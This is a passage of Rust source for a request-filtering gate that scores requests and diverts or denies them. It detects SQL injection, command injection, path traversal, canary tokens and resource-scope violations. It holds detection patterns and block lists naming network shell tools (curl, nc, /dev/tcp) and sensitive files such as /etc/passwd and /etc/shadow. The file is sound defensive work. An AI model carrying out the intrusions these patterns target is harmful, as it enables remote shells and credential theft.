//! First-request structural invariants and the response egress gate.
//!
//! All principals, resource scopes, canary markers, command routes, and sensitive
//! egress tokens are driven dynamically by `crate::policy::PolicyConfig`.

use crate::json::{parse_json, JsonValue};
use crate::policy::{PolicyConfig, PolicyPrincipal};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
#[non_exhaustive]
pub enum Action {
    /// Let the request through.
    Allow,
    /// Hand the caller to a decoy instead of the real service.
    Divert,
    /// Refuse the request outright.
    Deny,
}

impl Action {
    pub fn as_str(&self) -> &'static str {
        match self {
            Action::Allow => "allow",
            Action::Divert => "shunt_twin",
            Action::Deny => "deny_403",
        }
    }

    /// Parse a wire label. Anything unrecognised diverts, the cautious default.
    pub fn from_str_or_divert(s: &str) -> Self {
        match s {
            "allow" => Action::Allow,
            "deny_403" => Action::Deny,
            _ => Action::Divert,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
#[must_use]
pub struct InvariantResult {
    pub allowed: bool,
    pub cwe: Option<String>,
    pub reason: Option<String>,
    pub score_delta: i32,
    pub action: Action,
}

impl InvariantResult {
    pub fn allow() -> Self {
        Self {
            allowed: true,
            cwe: None,
            reason: None,
            score_delta: 0,
            action: Action::Allow,
        }
    }

    pub fn deny(cwe: &str, reason: &str, score_delta: i32, action: Action) -> Self {
        Self {
            allowed: false,
            cwe: Some(cwe.to_string()),
            reason: Some(reason.to_string()),
            score_delta,
            action,
        }
    }
}

const COLLECTION_KEYS: &[&str] = &[
    "units",
    "items",
    "manifests",
    "shipments",
    "records",
    "results",
    "depots",
];

const SINGLE_RECORD_KEYS: &[&str] = &["unit", "item", "manifest", "depot", "record", "shipment"];

pub fn get_header_ci<'a>(headers: &'a [(String, String)], name: &str) -> Option<&'a str> {
    headers
        .iter()
        .find(|(k, _)| k.eq_ignore_ascii_case(name))
        .map(|(_, v)| v.as_str())
}

pub fn percent_decode(input: &str) -> String {
    let bytes = input.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%' && i + 2 < bytes.len() {
            if let (Some(hi), Some(lo)) = (hex_val(bytes[i + 1]), hex_val(bytes[i + 2])) {
                out.push((hi << 4) | lo);
                i += 3;
                continue;
            }
        }
        out.push(bytes[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

pub fn form_url_decode(input: &str) -> String {
    let replaced = input.replace('+', " ");
    percent_decode(&replaced)
}

fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

pub fn contains_canary_token_with_policy(policy: &PolicyConfig, text: &str) -> bool {
    if policy.contains_canary_raw(text) {
        return true;
    }
    let decoded = percent_decode(text);
    decoded != text && policy.contains_canary_raw(&decoded)
}

fn is_word_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_'
}

fn skip_ws_bytes(bytes: &[u8], mut idx: usize) -> usize {
    while idx < bytes.len() && bytes[idx].is_ascii_whitespace() {
        idx += 1;
    }
    idx
}

fn has_keyword_ws_keyword(lower: &[u8], first: &[u8], second: &[u8]) -> bool {
    if lower.len() < first.len() + 1 + second.len() {
        return false;
    }
    let mut i = 0;
    while i + first.len() <= lower.len() {
        if &lower[i..i + first.len()] == first {
            let after = i + first.len();
            if after < lower.len() && lower[after].is_ascii_whitespace() {
                let next = skip_ws_bytes(lower, after);
                if next + second.len() <= lower.len() && &lower[next..next + second.len()] == second
                {
                    return true;
                }
            }
        }
        i += 1;
    }
    false
}

fn has_fn_call(lower: &[u8], name: &[u8]) -> bool {
    if lower.len() < name.len() + 1 {
        return false;
    }
    let mut i = 0;
    while i + name.len() < lower.len() {
        if &lower[i..i + name.len()] == name {
            let next = skip_ws_bytes(lower, i + name.len());
            if next < lower.len() && lower[next] == b'(' {
                return true;
            }
        }
        i += 1;
    }
    false
}

fn has_word_arith(lower: &[u8], word: &[u8]) -> bool {
    if lower.len() < word.len() + 2 {
        return false;
    }
    let mut i = 0;
    while i + word.len() < lower.len() {
        if &lower[i..i + word.len()] == word {
            // Require true SQL token boundary before `lat`/`lon` (never Base64 `+` or `/`)
            let boundary_before = i == 0
                || matches!(
                    lower[i - 1],
                    b' ' | b'\t' | b'\n' | b'\r' | b'(' | b',' | b'='
                );
            if boundary_before {
                let after_word = i + word.len();
                let next = skip_ws_bytes(lower, after_word);
                if next < lower.len() && matches!(lower[next], b'+' | b'-' | b'*' | b'/') {
                    let had_ws_before = next > after_word;
                    let op = lower[next];
                    let rhs = skip_ws_bytes(lower, next + 1);
                    if rhs < lower.len() {
                        if op == b'-' && !had_ws_before {
                            // Avoid false positives on hyphenated identifiers like `lat-1` or `lon-east`;
                            // still catch coordinate math like `lon-0.5` or `lat-.01`.
                            let mut j = rhs;
                            let mut has_digit = false;
                            let mut has_dot = false;
                            while j < lower.len() && (lower[j].is_ascii_digit() || lower[j] == b'.')
                            {
                                if lower[j].is_ascii_digit() {
                                    has_digit = true;
                                } else {
                                    has_dot = true;
                                }
                                j += 1;
                            }
                            if has_digit && has_dot {
                                return true;
                            }
                        } else if lower[rhs].is_ascii_digit()
                            || lower[rhs] == b'.'
                            || lower[rhs] == b'('
                        {
                            return true;
                        }
                    }
                }
            }
        }
        i += 1;
    }
    false
}

/// Returns true if `b` contains a non-contraction SQL single quote (excludes English
/// apostrophes embedded between letters like `o'brien`, `don't`, `d'angelo`).
fn has_non_contraction_quote(b: &[u8]) -> bool {
    for (i, &ch) in b.iter().enumerate() {
        if ch == b'\'' {
            let prev_alpha = i > 0 && b[i - 1].is_ascii_alphabetic();
            let next_alpha = i + 1 < b.len() && b[i + 1].is_ascii_alphabetic();
            if !(prev_alpha && next_alpha) {
                return true;
            }
        }
    }
    false
}

/// Detect SQL `--` comments while avoiding false positives on CLI flags (`--verbose`,
/// `--dry-run`) and normal English dashes (`Capt. O'Brien -- multispectral pass; --gain=1.2`).
fn has_sql_double_dash_comment(lower_str: &str) -> bool {
    let b = lower_str.as_bytes();
    let has_sql_context = has_non_contraction_quote(b)
        || has_keyword_ws_keyword(b, b"union", b"select")
        || has_keyword_ws_keyword(b, b"drop", b"table")
        || has_keyword_ws_keyword(b, b"delete", b"from")
        || has_keyword_ws_keyword(b, b"insert", b"into")
        || has_keyword_ws_keyword(b, b"select", b"from");

    let mut i = 0;
    while i + 1 < b.len() {
        if b[i] == b'-' && b[i + 1] == b'-' {
            // Immediately preceded by quote, semicolon, or closing paren (`admin'--`, `1)--`)
            if i > 0 && matches!(b[i - 1], b'\'' | b'"' | b';' | b')') {
                return true;
            }
            // Followed by end-of-string or whitespace (never CLI flag `--verbose`) WITH SQL context
            let after = i + 2;
            let followed_by_eos_or_ws =
                after == b.len() || b[after].is_ascii_whitespace() || b[after] == b'+';
            if followed_by_eos_or_ws && has_sql_context {
                return true;
            }
            i += 2;
            continue;
        }
        i += 1;
    }
    false
}

/// True if `kw` occurs in `b` at `i` as a whole word (ASCII lower-case input).
fn word_at(b: &[u8], i: usize, kw: &[u8]) -> bool {
    i + kw.len() <= b.len()
        && &b[i..i + kw.len()] == kw
        && (i + kw.len() == b.len() || !is_word_byte(b[i + kw.len()]))
}

/// `union [all|distinct] select` with arbitrary whitespace between the words.
fn has_union_select(b: &[u8]) -> bool {
    let mut i = 0;
    while i + 5 <= b.len() {
        if word_at(b, i, b"union") && (i == 0 || !is_word_byte(b[i - 1])) {
            let mut j = skip_ws_bytes(b, i + 5);
            if j > i + 5 {
                for modifier in [&b"all"[..], &b"distinct"[..]] {
                    if word_at(b, j, modifier) {
                        let k = skip_ws_bytes(b, j + modifier.len());
                        if k > j + modifier.len() {
                            j = k;
                        }
                        break;
                    }
                }
                if word_at(b, j, b"select") {
                    return true;
                }
            }
        }
        i += 1;
    }
    false
}

/// Numeric tautology `N = N` for any integer literal (`2=2`, `10 = 10`), not only `1=1`.
fn has_numeric_tautology(b: &[u8]) -> bool {
    let mut i = 0;
    while i < b.len() {
        if b[i].is_ascii_digit() && (i == 0 || !(is_word_byte(b[i - 1]) || b[i - 1] == b'.')) {
            let start = i;
            while i < b.len() && b[i].is_ascii_digit() {
                i += 1;
            }
            let lhs = &b[start..i];
            let j = skip_ws_bytes(b, i);
            if j < b.len() && b[j] == b'=' {
                let k = skip_ws_bytes(b, j + 1);
                let end = k + lhs.len();
                if end <= b.len()
                    && &b[k..end] == lhs
                    && (end == b.len() || !(is_word_byte(b[end]) || b[end] == b'.'))
                {
                    return true;
                }
            }
        } else {
            i += 1;
        }
    }
    false
}

/// After a breakout quote: `and|or <operand> <comparison>` (`' AND 2=2`, `' and x like 'a`).
/// The comparison requirement keeps ordinary prose (`'hello' and goodbye`) clean.
fn boolean_clause_follows(b: &[u8], j: usize) -> bool {
    let after = if word_at(b, j, b"and") {
        j + 3
    } else if word_at(b, j, b"or") {
        j + 2
    } else {
        return false;
    };
    let mut k = skip_ws_bytes(b, after);
    if k == after {
        return false;
    }
    // Operand: identifier / number / quoted literal / parenthesised expression start
    let operand_start = k;
    if k < b.len() && (b[k] == b'\'' || b[k] == b'"') {
        let q = b[k];
        k += 1;
        while k < b.len() && b[k] != q {
            k += 1;
        }
        if k < b.len() {
            k += 1;
        }
    } else {
        while k < b.len() && (is_word_byte(b[k]) || matches!(b[k], b'.' | b'(' | b')')) {
            k += 1;
        }
    }
    if k == operand_start {
        return false;
    }
    let k = skip_ws_bytes(b, k);
    if k >= b.len() {
        return false;
    }
    if matches!(b[k], b'=' | b'<' | b'>') || b[k..].starts_with(b"!=") {
        return true;
    }
    [
        &b"like"[..],
        b"glob",
        b"regexp",
        b"rlike",
        b"ilike",
        b"between",
        b"in",
        b"is",
        b"not",
    ]
    .iter()
    .any(|kw| word_at(b, k, kw))
}

/// After a breakout quote: a SQL operator or clause keyword that does not occur after a quote
/// in ordinary prose (`' GLOB '*'`, `' LIKE '%`, `' ORDER BY 1`, `' LIMIT 1`, `'='`, `'||'`).
fn sql_operator_follows_quote(b: &[u8], j: usize) -> bool {
    for kw in [&b"glob"[..], b"regexp", b"rlike", b"ilike", b"having"] {
        if word_at(b, j, kw) {
            return true;
        }
    }
    if word_at(b, j, b"like") || word_at(b, j, b"in") {
        let len = if b[j] == b'l' { 4 } else { 2 };
        let k = skip_ws_bytes(b, j + len);
        if k < b.len() && matches!(b[k], b'\'' | b'"' | b'%' | b'(') {
            return true;
        }
    }
    for (first, second) in [(&b"order"[..], &b"by"[..]), (b"group", b"by")] {
        if word_at(b, j, first) {
            let k = skip_ws_bytes(b, j + first.len());
            if k > j + first.len() && word_at(b, k, second) {
                return true;
            }
        }
    }
    if word_at(b, j, b"limit") {
        let k = skip_ws_bytes(b, j + 5);
        if k > j + 5 && k < b.len() && b[k].is_ascii_digit() {
            return true;
        }
    }
    // '=' / '||' string comparison or concatenation directly against another literal
    if b[j] == b'=' || b[j..].starts_with(b"||") {
        let k = skip_ws_bytes(b, j + if b[j] == b'=' { 1 } else { 2 });
        if k < b.len() && b[k] == b'\'' {
            return true;
        }
    }
    false
}

/// `name ( <number> )` or `name ( <number> ,`: a call whose first argument is a
/// bare number, as in `sleep(5)`.
fn has_fn_call_with_numeric_arg(lower: &[u8], name: &[u8]) -> bool {
    let mut i = 0;
    while i + name.len() < lower.len() {
        if &lower[i..i + name.len()] == name && (i == 0 || !is_word_byte(lower[i - 1])) {
            let open = skip_ws_bytes(lower, i + name.len());
            if open < lower.len() && lower[open] == b'(' {
                let arg = skip_ws_bytes(lower, open + 1);
                let mut end = arg;
                while end < lower.len() && lower[end].is_ascii_digit() {
                    end += 1;
                }
                // The number must be a whole argument: "sleep (8 hours)" is prose.
                let close = skip_ws_bytes(lower, end);
                if end > arg && close < lower.len() && matches!(lower[close], b')' | b',') {
                    return true;
                }
            }
        }
        i += 1;
    }
    false
}

/// Time-delay and heavy-query probes used by blind SQL injection
/// (`sleep(5)`, `benchmark(5000000,…)`, `waitfor delay`, `generate_series(…)`).
fn has_blind_sqli_probe(lower_str: &str) -> bool {
    let b = lower_str.as_bytes();
    has_fn_call_with_numeric_arg(b, b"sleep")
        || has_fn_call_with_numeric_arg(b, b"benchmark")
        || has_fn_call(b, b"generate_series")
        || has_fn_call(b, b"make_set")
        || has_fn_call(b, b"extractvalue")
        || has_fn_call(b, b"updatexml")
        || has_keyword_ws_keyword(b, b"waitfor", b"delay")
        || lower_str.contains("dbms_pipe.")
        || lower_str.contains("dbms_lock.")
        || lower_str.contains("sysibm.")
}

/// A boolean clause comparing two numbers or a number with a subquery:
/// `or 3400=6002`, `and (7597=8422)`, `or 8421=(select …`. Ordinary prose
/// rarely puts a comparison of long numbers straight after `and`/`or`.
fn has_boolean_numeric_comparison(b: &[u8]) -> bool {
    let mut i = 0;
    while i < b.len() {
        let at_word_start = i == 0 || !is_word_byte(b[i - 1]);
        let kw_len = if at_word_start && word_at(b, i, b"and") {
            3
        } else if at_word_start && word_at(b, i, b"or") {
            2
        } else {
            i += 1;
            continue;
        };
        let mut j = i + kw_len;
        i += kw_len;
        // Operand may be wrapped in parentheses and negated.
        loop {
            j = skip_ws_bytes(b, j);
            if j < b.len() && b[j] == b'(' {
                j += 1;
            } else if word_at(b, j, b"not") {
                j += 3;
            } else {
                break;
            }
        }
        let digits_start = j;
        while j < b.len() && b[j].is_ascii_digit() {
            j += 1;
        }
        if j == digits_start {
            continue;
        }
        let long_number = j - digits_start >= 3;
        j = skip_ws_bytes(b, j);
        let op_start = j;
        while j < b.len() && matches!(b[j], b'=' | b'<' | b'>' | b'!') {
            j += 1;
        }
        if j == op_start {
            continue;
        }
        j = skip_ws_bytes(b, j);
        // Small numbers are left alone ("is 5 or 6 > 4?"); injection tools
        // compare long random numbers or a subquery.
        let rhs_number = j < b.len() && b[j].is_ascii_digit();
        if (long_number && rhs_number) || b[j.min(b.len())..].starts_with(b"(select") {
            return true;
        }
    }
    false
}

/// `order by <n>` closed by a comment marker: the column-count probe
/// (`order by 1#`, `order by 3--`). Prose such as "order by 5" has no marker.
fn has_order_by_probe(b: &[u8]) -> bool {
    let mut i = 0;
    while i + 8 <= b.len() {
        if word_at(b, i, b"order") && (i == 0 || !is_word_byte(b[i - 1])) {
            let by = skip_ws_bytes(b, i + 5);
            if by > i + 5 && word_at(b, by, b"by") {
                let mut j = skip_ws_bytes(b, by + 2);
                let digits_start = j;
                while j < b.len() && b[j].is_ascii_digit() {
                    j += 1;
                }
                let tail = skip_ws_bytes(b, j);
                if j > digits_start && (b[tail..].starts_with(b"#") || b[tail..].starts_with(b"--"))
                {
                    return true;
                }
            }
        }
        i += 1;
    }
    false
}

fn matches_sqli_single(text: &str) -> bool {
    let lower_str = text.to_ascii_lowercase();
    let b = lower_str.as_bytes();

    // Direct high-confidence SQLi checks (avoiding benign prose FPs on `--` and `base64`)
    if has_sql_double_dash_comment(&lower_str)
        || lower_str.contains("/*")
        || lower_str.contains("sqlite_master")
        || lower_str.contains("sqlite_schema")
        || lower_str.contains("sqlite_temp_")
        || lower_str.contains("information_schema")
        || lower_str.contains("pg_catalog")
    {
        return true;
    }

    // union\s+(all|distinct\s+)?select
    if has_keyword_ws_keyword(b, b"union", b"select") || has_union_select(b) {
        return true;
    }

    // N = N numeric tautology (2=2, 10 = 10)
    if has_numeric_tautology(b) {
        return true;
    }

    // Blind-injection probes: time delays, boolean numeric tests, column counting
    if has_blind_sqli_probe(&lower_str)
        || has_boolean_numeric_comparison(b)
        || has_order_by_probe(b)
    {
        return true;
    }

    // hex\s*(, char\s*(, group_concat\s*(, base64\s*(
    if has_fn_call(b, b"hex")
        || has_fn_call(b, b"char")
        || has_fn_call(b, b"group_concat")
        || has_fn_call(b, b"base64")
        || has_fn_call(b, b"string_agg")
        || has_fn_call(b, b"sqlite_version")
        || has_fn_call(b, b"load_extension")
        || has_fn_call(b, b"randomblob")
        || has_fn_call(b, b"pg_sleep")
    {
        return true;
    }

    // \blat\s*[+\-*/] and \blon\s*[+\-*/]
    if has_word_arith(b, b"lat") || has_word_arith(b, b"lon") {
        return true;
    }

    // Quote-initiated SQLi: '\s*or\s, '\s*or\s*', '\s*;, '\s*union\b
    for (i, &ch) in b.iter().enumerate() {
        if ch == b'\'' {
            let j = skip_ws_bytes(b, i + 1);
            if j < b.len() {
                if b[j] == b';' {
                    return true;
                }
                if b[j..].starts_with(b"or") {
                    let after_or = j + 2;
                    if after_or < b.len() {
                        if b[after_or].is_ascii_whitespace() {
                            return true;
                        }
                        let after_ws = skip_ws_bytes(b, after_or);
                        if after_ws < b.len() && b[after_ws] == b'\'' {
                            return true;
                        }
                    }
                }
                if b[j..].starts_with(b"union") {
                    let after_u = j + 5;
                    if after_u == b.len() || !is_word_byte(b[after_u]) {
                        return true;
                    }
                }
                // Quote breakout into a boolean clause or SQL operator. English contractions
                // and possessives (`o'brien`, `don't`) are not breakout quotes.
                let prev_alpha = i > 0 && b[i - 1].is_ascii_alphabetic();
                let next_alpha = i + 1 < b.len() && b[i + 1].is_ascii_alphabetic();
                if !(prev_alpha && next_alpha)
                    && (boolean_clause_follows(b, j) || sql_operator_follows_quote(b, j))
                {
                    return true;
                }
            }
        } else if ch == b';' {
            // ;\s*select
            let j = skip_ws_bytes(b, i + 1);
            if b[j..].starts_with(b"select") {
                return true;
            }
        } else if ch == b'1' {
            // 1\s*=\s*1
            let j = skip_ws_bytes(b, i + 1);
            if j < b.len() && b[j] == b'=' {
                let k = skip_ws_bytes(b, j + 1);
                if k < b.len() && b[k] == b'1' {
                    return true;
                }
            }
        }
    }

    false
}

pub fn matches_sqli(text: &str) -> bool {
    if matches_sqli_single(text) {
        return true;
    }
    let decoded = percent_decode(text);
    decoded != text && matches_sqli_single(&decoded)
}

fn matches_cmdi_single(text: &str) -> bool {
    text.bytes().any(|b| {
        matches!(
            b,
            b';' | b'&' | b'|' | b'`' | b'$' | b'>' | b'<' | b'\n' | b'\r'
        )
    })
}

pub fn matches_cmdi(text: &str) -> bool {
    if matches_cmdi_single(text) {
        return true;
    }
    let decoded = percent_decode(text);
    decoded != text && matches_cmdi_single(&decoded)
}

const UNIVERSAL_SHELL_CMDS: &[&str] = &[
    "cat", "id", "whoami", "uname", "sh", "bash", "zsh", "dash", "ksh", "curl", "wget", "nc",
    "ncat", "netcat", "python", "python3", "perl", "ruby", "php", "awk", "sed", "echo", "env",
    "printenv", "ls", "ps", "pwd", "chmod", "chown", "rm", "cp", "mv", "touch", "head", "tail",
    "grep", "find", "xargs", "base64", "ping", "nslookup", "dig", "ssh", "scp", "dd", "mkfifo",
    "sleep", "exec", "eval", "kill", "hostname", "ifconfig", "ip", "ss", "netstat",
];

fn starts_with_shell_command(rest: &[u8]) -> bool {
    let idx = skip_ws_bytes(rest, 0);
    if idx >= rest.len() {
        return false;
    }
    let tail = &rest[idx..];
    // Absolute executable/system paths like /bin/sh, /usr/bin/id, /sbin/..., /etc/passwd
    if tail.starts_with(b"/bin/")
        || tail.starts_with(b"/usr/bin/")
        || tail.starts_with(b"/sbin/")
        || tail.starts_with(b"/usr/sbin/")
        || tail.starts_with(b"/etc/")
    {
        return true;
    }
    // Extract leading ASCII command token (letters/digits/underscore)
    let mut end = 0;
    while end < tail.len() && (tail[end].is_ascii_alphanumeric() || tail[end] == b'_') {
        end += 1;
    }
    if end == 0 {
        return false;
    }
    // Must be bounded by end-of-string or whitespace / shell delimiter / path / flag
    if end < tail.len()
        && !matches!(
            tail[end],
            b' ' | b'\t'
                | b'\n'
                | b'\r'
                | b';'
                | b'|'
                | b'&'
                | b'>'
                | b'<'
                | b')'
                | b'`'
                | b'\''
                | b'"'
                | b'/'
        )
    {
        return false;
    }
    if let Ok(tok) = std::str::from_utf8(&tail[..end]) {
        UNIVERSAL_SHELL_CMDS.contains(&tok)
    } else {
        false
    }
}

/// High-confidence universal OS Command Injection detector (CWE-78) safe to run
/// across ALL routes (even routes omitted from `policy.command_routes`), designed
/// to stop cold single-shot RCE zero-days with near-zero false positives on normal text.
fn matches_universal_cmdi_single(text: &str) -> bool {
    let lower = text.to_ascii_lowercase();
    let b = lower.as_bytes();

    // 1. Subshell expansion `$(...)` with non-empty content
    if let Some(pos) = lower.find("$(") {
        if let Some(close_rel) = lower[pos + 2..].find(')') {
            let inner = lower[pos + 2..pos + 2 + close_rel].trim();
            if !inner.is_empty() {
                return true;
            }
        }
    }

    // 2. Single-backtick command substitution `` `cmd` `` containing a shell command or path
    //    (skip Markdown double/triple backtick fences like ```python ... ```).
    let mut search = 0;
    while let Some(rel) = lower[search..].find('`') {
        let tick_pos = search + rel;
        // Skip multi-backtick Markdown fences (`` or ```)
        if tick_pos + 1 < b.len() && b[tick_pos + 1] == b'`' {
            let mut run_end = tick_pos + 1;
            while run_end < b.len() && b[run_end] == b'`' {
                run_end += 1;
            }
            search = run_end;
            continue;
        }
        let start = tick_pos + 1;
        if let Some(end_rel) = lower[start..].find('`') {
            let end_pos = start + end_rel;
            // Ignore if closing tick is actually a multi-backtick fence or spans newlines
            let closing_is_fence = end_pos + 1 < b.len() && b[end_pos + 1] == b'`';
            let inner = &b[start..end_pos];
            if !closing_is_fence && !inner.contains(&b'\n') && starts_with_shell_command(inner) {
                return true;
            }
            search = end_pos + 1;
        } else {
            break;
        }
    }

    // 2b. The whole value is an absolute path to a system binary (`/bin/ls -al`),
    //     or a PHP-style shell call with a quoted command (`system('id')`).
    let trimmed = lower.trim_start().as_bytes();
    if [&b"/bin/"[..], b"/usr/bin/", b"/sbin/", b"/usr/sbin/"]
        .iter()
        .any(|prefix| trimmed.starts_with(prefix))
    {
        return true;
    }
    for name in [&b"system"[..], b"passthru", b"shell_exec"] {
        let mut from = 0;
        while let Some(rel) = lower[from..].find(std::str::from_utf8(name).unwrap_or("")) {
            let at = from + rel;
            let open = skip_ws_bytes(b, at + name.len());
            let word_start = at == 0 || !is_word_byte(b[at - 1]);
            if word_start && open < b.len() && b[open] == b'(' {
                let arg = skip_ws_bytes(b, open + 1);
                if arg < b.len() && matches!(b[arg], b'\'' | b'"') {
                    return true;
                }
            }
            from = at + name.len();
        }
    }

    // 3. Direct /dev/tcp or /etc/ redirections
    if lower.contains("/dev/tcp/") || lower.contains("/dev/udp/") {
        return true;
    }

    // 4. Shell separator (`;`, `|`, `&&`, `||`, `\n`, `\r`) followed by a known shell command or /bin/ path
    let mut i = 0;
    while i < b.len() {
        let sep_len = match b[i] {
            b';' | b'\n' | b'\r' => 1,
            b'|' => {
                if i + 1 < b.len() && b[i + 1] == b'|' {
                    2
                } else {
                    1
                }
            }
            b'&' => {
                if i + 1 < b.len() && b[i + 1] == b'&' {
                    2
                } else {
                    0
                }
            }
            b'<' | b'>' => {
                let after = skip_ws_bytes(b, i + 1);
                if b[after..].starts_with(b"/etc/") || b[after..].starts_with(b"/tmp/") {
                    return true;
                }
                0
            }
            _ => 0,
        };
        if sep_len > 0 && starts_with_shell_command(&b[i + sep_len..]) {
            return true;
        }
        i += if sep_len > 0 { sep_len } else { 1 };
    }

    false
}

pub fn matches_universal_cmdi(text: &str) -> bool {
    if matches_universal_cmdi_single(text) {
        return true;
    }
    let once = percent_decode(text);
    if once != text && matches_universal_cmdi_single(&once) {
        return true;
    }
    let twice = percent_decode(&once);
    twice != once && matches_universal_cmdi_single(&twice)
}

fn matches_traversal_or_null_single(text: &str) -> bool {
    if text.as_bytes().contains(&0) {
        return true;
    }
    let lower = text.to_ascii_lowercase();
    lower.contains("%00")
        || lower.contains("%2500")
        || lower.contains("../")
        || lower.contains("..\\")
        || lower.contains("/..")
        || lower.contains("\\..")
        || lower.contains("....//")
        || lower.contains("%2e%2e")
        || lower.contains("..%2f")
        || lower.contains("..%5c")
}

/// Well-known sensitive files requested directly, with no `../` needed.
const SENSITIVE_FILES: [&str; 9] = [
    "/etc/passwd",
    "/etc/shadow",
    "/proc/self/",
    "boot.ini",
    "win.ini",
    "web-inf/web.xml",
    "web-inf\\web.xml",
    "file:/",
    "0x2e0x2e",
];

fn matches_sensitive_file_single(text: &str) -> bool {
    let lower = text.to_ascii_lowercase();
    SENSITIVE_FILES.iter().any(|needle| lower.contains(needle))
}

/// A direct reference to a well-known sensitive file (`/etc/passwd`,
/// `c:/boot.ini`, `file:/…`), raw or percent-encoded once.
pub fn matches_sensitive_file(text: &str) -> bool {
    if matches_sensitive_file_single(text) {
        return true;
    }
    let decoded = percent_decode(text);
    decoded != text && matches_sensitive_file_single(&decoded)
}

pub fn matches_traversal_or_null_byte(text: &str) -> bool {
    if matches_traversal_or_null_single(text) {
        return true;
    }
    let once = percent_decode(text);
    if once != text && matches_traversal_or_null_single(&once) {
        return true;
    }
    let twice = percent_decode(&once);
    twice != once && matches_traversal_or_null_single(&twice)
}

/// Evaluate the structural invariants on an incoming request using `PolicyConfig`.
pub fn check_request_invariants_with_policy(
    policy: &PolicyConfig,
    method: &str,
    path: &str,
    query_params: &[(String, String)],
    body_json: Option<&JsonValue>,
    _headers: &[(String, String)],
    principal: Option<&PolicyPrincipal>,
) -> InvariantResult {
    let norm_path = percent_decode(path);
    let raw_text_fields = policy.raw_text_fields_for(&norm_path);
    let mut body_strings = Vec::new();
    let mut syntax_body_strings = Vec::new();
    if let Some(body) = body_json {
        body.collect_strings(&mut body_strings);
        collect_syntax_check_strings(body, raw_text_fields, &mut syntax_body_strings);
    }
    let req = InvariantInput {
        policy,
        method,
        path,
        norm_path: &norm_path,
        query_params,
        body_json,
        principal,
        raw_text_fields,
        body_strings: &body_strings,
        syntax_body_strings: &syntax_body_strings,
    };

    // Order is part of the contract: the first failing check names the finding.
    const CHECKS: [fn(&InvariantInput<'_>) -> Option<InvariantResult>; 8] = [
        check_canary_trip,
        check_traversal,
        check_restricted_prefix,
        check_resource_scope,
        check_command_injection,
        check_sql_injection,
        check_sensitive_file,
        check_mass_assignment,
    ];
    CHECKS
        .iter()
        .find_map(|check| check(&req))
        .unwrap_or_else(InvariantResult::allow)
}

/// Everything the request invariant checks read, gathered once per request.
struct InvariantInput<'a> {
    policy: &'a PolicyConfig,
    method: &'a str,
    path: &'a str,
    norm_path: &'a str,
    query_params: &'a [(String, String)],
    body_json: Option<&'a JsonValue>,
    principal: Option<&'a PolicyPrincipal>,
    raw_text_fields: Option<&'a [String]>,
    /// Every string value in the JSON body.
    body_strings: &'a [String],
    /// Body string values minus the fields the policy declares as raw text.
    syntax_body_strings: &'a [String],
}

/// Canary marker tripwire across path, query, and JSON body.
fn check_canary_trip(req: &InvariantInput<'_>) -> Option<InvariantResult> {
    let hit = |s: &str| contains_canary_token_with_policy(req.policy, s);
    let tripped = hit(req.path)
        || req.query_params.iter().any(|(k, v)| hit(k) || hit(v))
        || req.body_strings.iter().any(|s| hit(s));
    tripped.then(|| InvariantResult::deny("CWE-200", "canary_trip", 100, Action::Divert))
}

/// CWE-22 / CWE-158 path traversal and poison null byte (handles double encoding).
fn check_traversal(req: &InvariantInput<'_>) -> Option<InvariantResult> {
    let found = matches_traversal_or_null_byte(req.path)
        || req
            .query_params
            .iter()
            .any(|(_, v)| matches_traversal_or_null_byte(v))
        || req
            .body_strings
            .iter()
            .any(|s| matches_traversal_or_null_byte(s));
    found
        .then(|| InvariantResult::deny("CWE-22", "path_traversal_or_null_byte", 80, Action::Divert))
}

/// CWE-548 / CWE-200 policy-declared restricted path prefixes (e.g. /ftp, /metrics,
/// /.git). Unauthenticated access is diverted so recon tools receive decoys.
fn check_restricted_prefix(req: &InvariantInput<'_>) -> Option<InvariantResult> {
    (req.principal.is_none() && req.policy.is_restricted_prefix(req.norm_path))
        .then(|| InvariantResult::deny("CWE-548", "restricted_prefix_access", 80, Action::Divert))
}

/// Follow only named object fields. Arrays consume no path component, so
/// the same selector works for a single record, a batch, or a list of IDs.
/// Visit every matching key, including duplicates. No per-item allocation.
fn any_scoped_value(
    value: &JsonValue,
    path: Option<&str>,
    foreign: &impl Fn(&str) -> bool,
) -> bool {
    match (value, path) {
        (JsonValue::Array(items), _) => items.iter().any(|v| any_scoped_value(v, path, foreign)),
        (JsonValue::Object(fields), Some(path)) => {
            let (name, rest) = path
                .split_once('.')
                .map_or((path, None), |(head, tail)| (head, Some(tail)));
            fields
                .iter()
                .any(|(k, v)| k.eq_ignore_ascii_case(name) && any_scoped_value(v, rest, foreign))
        }
        (JsonValue::String(s), None) => foreign(s),
        _ => false,
    }
}

/// CWE-732 scope check on `GET <scope_route_prefix>{id}<scope_route_suffix>`,
/// and, on any method, on the query and body fields the policy names in
/// `scope_resource_fields`, `scope_value_fields` and the two JSON path maps.
fn check_resource_scope(req: &InvariantInput<'_>) -> Option<InvariantResult> {
    let deny = || InvariantResult::deny("CWE-732", "resource_scope_violation", 40, Action::Deny);
    let foreign_resource =
        |resource_id: &str| match (req.principal, req.policy.resource_scope(resource_id)) {
            (None, _) => true,
            (Some(p), Some(target_scope)) => p.scope != target_scope,
            (Some(_), None) => false,
        };
    if req.method.eq_ignore_ascii_case("GET")
        && req
            .policy
            .extract_scoped_resource(req.norm_path)
            .is_some_and(|id| foreign_resource(&id))
    {
        return Some(deny());
    }

    let foreign_scope = |scope: &str| req.principal.is_none_or(|p| p.scope != scope);
    let policy = req.policy;
    let check_paths = req.body_json.is_some()
        && (!policy.scope_resource_paths.is_empty() || !policy.scope_value_paths.is_empty());
    if !check_paths
        && policy.scope_resource_fields.is_empty()
        && policy.scope_value_fields.is_empty()
    {
        return None;
    }
    let route = PolicyConfig::canonicalize_route_path(req.norm_path).to_ascii_lowercase();
    if let Some(body) = req.body_json.filter(|_| check_paths) {
        let resources = policy.scope_resource_paths.get(&route);
        let scopes = policy.scope_value_paths.get(&route);
        if resources
            .into_iter()
            .flatten()
            .any(|p| any_scoped_value(body, Some(p), &foreign_resource))
